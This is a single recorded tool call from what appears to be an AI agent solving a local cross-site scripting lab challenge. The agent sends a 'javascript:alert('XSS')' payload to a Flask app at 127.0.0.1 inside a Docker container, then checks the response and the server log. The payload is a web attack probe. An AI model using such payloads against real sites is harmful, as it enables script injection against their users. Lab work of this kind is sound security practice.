# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"docker exec e741bfc9bcfe sh -c \"curl -s 'http://127.0.0.1:5001/page?url=javascript:alert(%27XSS%27)' | grep -A2 -i 'solution-text'; echo ---LOG---; tail -12 /tmp/flask5001.log\"","timeout":40},"identifier":"submit_payload_to_phantom_instance"}
```

